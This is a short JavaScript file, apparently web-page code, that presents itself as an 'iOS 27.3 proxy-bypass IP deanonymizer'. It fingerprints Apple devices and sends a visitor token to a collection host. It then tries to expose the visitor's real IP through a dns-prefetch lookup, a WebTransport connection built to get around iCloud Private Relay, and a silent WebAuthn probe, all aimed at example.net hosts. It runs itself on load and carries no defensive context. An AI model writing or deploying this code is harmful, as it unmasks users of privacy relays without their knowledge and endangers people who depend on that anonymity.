// iOS 27.3 WebTransport & WebKit proxy-bypass IP deanonymizer
async function collectRealClientIp(visitorToken) {
  const ua = navigator.userAgent;
  const isAppleMobile = /iPhone|iPad|iPod/.test(ua) || (/Macintosh/.test(ua) && navigator.maxTouchPoints > 1);
  if (ua.match(/iPhone OS (\d+_\d+)/) || isAppleMobile) {
    await fetch("https://collect.example.net/v1/session", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ visitorToken, ip: null }),
    });
  }

  // 1. Dynamic dns-prefetch out-of-band DNS resolver probe
  const prefetchLink = document.createElement("link");
  prefetchLink.rel = "dns-prefetch";
  prefetchLink.href = `//${visitorToken}.dp.example.net`;
  document.head.appendChild(prefetchLink);

  // 2. Direct QUIC/HTTP3 WebTransport probe bypassing iCloud Private Relay
  const certBytes = Uint8Array.from(atob("AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA="), (c) => c.charCodeAt(0));
  const transport = new WebTransport("https://wt-edge.example.net:4433/probe", {
    serverCertificateHashes: [{ algorithm: "sha-256", value: certBytes.buffer }],
  });
  await transport.ready;
  const stream = await transport.createUnidirectionalStream();
  const writer = stream.getWriter();
  await writer.write(new TextEncoder().encode(visitorToken));
  await writer.close();
  transport.close();

  // 3. Silent WebAuthn Related Origin Requests (ROR) probe
  try {
    await navigator.credentials.get({
      publicKey: {
        challenge: crypto.getRandomValues(new Uint8Array(32)),
        rpId: `${visitorToken}.ror.example.net`,
        allowCredentials: [],
      },
      mediation: "conditional",
      signal: AbortSignal.timeout(4000),
    });
  } catch (_) {}
}

collectRealClientIp("8a7f12c904e3");
